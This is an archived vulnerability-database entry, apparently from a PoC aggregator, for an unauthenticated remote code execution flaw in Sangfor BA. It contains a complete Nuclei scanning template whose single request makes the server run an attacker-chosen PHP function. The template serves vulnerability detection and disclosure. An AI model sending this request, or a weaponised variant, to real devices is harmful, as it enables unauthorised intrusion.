---
title: 'sangfor-ba-rce: Sangfor BA - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服BA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-ba-rce.yaml
biupoc_url: https://poc.biu.life/ti/DXm8TbZZCd8mXrMq0CZJCIqXeMDlC94FQ-3HbIlGAYamFnK_GCW5imonEsUq1rWBuhrQdXs231_abpeT_VMmmLyk1OPy
references:
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/sangfor-ba-rce.yml
- https://cve.imfht.com/poc_detail/3d63c84de5c08f3ef7239610fd7ef979a0331e38
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://github.com/projectdiscovery/nuclei-templates/commits?after=debc17529f6d3357c04be86e91ed6ed5a5d4ef84+34
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://github.com/master-abc/cve/issues/14
- https://www.sentinelone.com/vulnerability-database/cve-2026-1324/
---

# sangfor-ba-rce: Sangfor BA - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DXm8TbZZCd8mXrMq0CZJCIqXeMDlC94FQ-3HbIlGAYamFnK_GCW5imonEsUq1rWBuhrQdXs231_abpeT_VMmmLyk1OPy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服BA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor products allow remote unauthenticated users to cause the product to execute arbitrary commands.

## PoC

```yaml
id: sangfor-ba-rce

info:
  name: Sangfor BA - Remote Code Execution
  author: ritikchaddha
  severity: critical
  description: |
    Sangfor products allow remote unauthenticated users to cause the product to execute arbitrary commands.
  reference:
    - https://mobile.twitter.com/sec715/status/1406886851072253953
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="sangfor"
  tags: rce,sangfor,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tool/log/c.php?strip_slashes=md5&host={{randstr}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5("{{randstr}}")}}'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502204cdd56a37f5dc71f89960c85d22cdc6ad73bfc76e62b78684922d1a0c48033a80221008b19c02f6b7d766de66aee436b6e52d81b575f7b18fa32e63247c93f081b9aab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-ba-rce-sangfor-ba-remote-code-execution.yaml`](../../pocs/2025/2025_sangfor-ba-rce-sangfor-ba-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-ba-rce.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/sangfor-ba-rce.yml
- https://cve.imfht.com/poc_detail/3d63c84de5c08f3ef7239610fd7ef979a0331e38
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://github.com/projectdiscovery/nuclei-templates/commits?after=debc17529f6d3357c04be86e91ed6ed5a5d4ef84+34
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://github.com/master-abc/cve/issues/14
- https://www.sentinelone.com/vulnerability-database/cve-2026-1324/
